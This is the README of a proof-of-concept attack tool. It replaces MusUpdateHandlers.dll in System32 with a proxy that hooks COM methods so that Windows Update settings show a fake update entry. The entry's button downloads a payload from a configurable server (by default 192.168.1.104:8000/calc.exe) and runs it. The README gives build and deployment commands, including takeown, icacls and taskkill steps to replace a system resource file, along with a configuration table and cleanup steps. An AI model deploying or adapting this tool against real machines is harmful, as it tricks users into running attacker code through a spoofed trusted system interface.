# Windows Update Fake Entry PoC

Injects controllable fake updates into the **Settings > Windows Update** page by proxying `MusUpdateHandlers.dll` and patching 3 ISettingItem COM vtable slots (`get_Description`, `get_IsUpdating`, `GetProperty`). The fake entry displays arbitrary text, status, and triggers payload download + execution on button click.

## POC
https://x.com/papadelospapas_/status/2132105044925276399/video/1

![image](https://pbs.twimg.com/media/HZRYJ25XsAAfuct?format=jpg&name=large)

## Requirements

- Local Administrator on the target machine
- Windows 10 / 11
- HTTP/S server hosting the payload

## Build

```bash
x86_64-w64-mingw32-gcc -shared -o MusUpdateHandlers.dll mu_proxy_main.c mu_proxy_main.def -lole32 -loleaut32 -O2
```

## Usage

```batch
:: 1. Backup original DLL
copy C:\Windows\System32\MusUpdateHandlers.dll C:\Windows\System32\MusUpdateHandlers_real.dll

:: 2. Deploy proxy
copy MusUpdateHandlers.dll C:\Windows\System32\MusUpdateHandlers.dll

:: 3. Open Settings > Windows Update, fake entry appears
start ms-settings:windowsupdate
```

### Optional: change button text

Replace the included `MusUpdateHandlers1_patched.dll.mui` to rename "Check for updates" to "Install Update":

```batch
takeown /f C:\Windows\System32\en-US\MusUpdateHandlers1.dll.mui
icacls C:\Windows\System32\en-US\MusUpdateHandlers1.dll.mui /grant Administrators:F
taskkill /f /im SystemSettings.exe
copy /y MusUpdateHandlers1_patched.dll.mui C:\Windows\System32\en-US\MusUpdateHandlers1.dll.mui
```

## Configuration

Edit these values in `mu_proxy_main.c`:

| What | Where | Default |
|------|-------|---------|
| Update title | `Hook_GetProperty` -> `UpdateSubStatusText` | `2099-13 Update to infect your computer (KB6969420)` |
| Status text | `Hook_GetDescription` / `UpdateStatusDescription` | `Your PC is being hacked right now` |
| Payload URL | `DownloadAndExecThread` -> `URLDownloadToFileW` | `http://192.168.1.104:8000/calc.exe` |
| Click delay | `ReadyTimerThread` -> `Sleep()` | `6000` ms |

## Cleanup

```batch
:: Restore original DLL
copy C:\Windows\System32\MusUpdateHandlers_real.dll C:\Windows\System32\MusUpdateHandlers.dll
del C:\Windows\System32\MusUpdateHandlers_real.dll
```
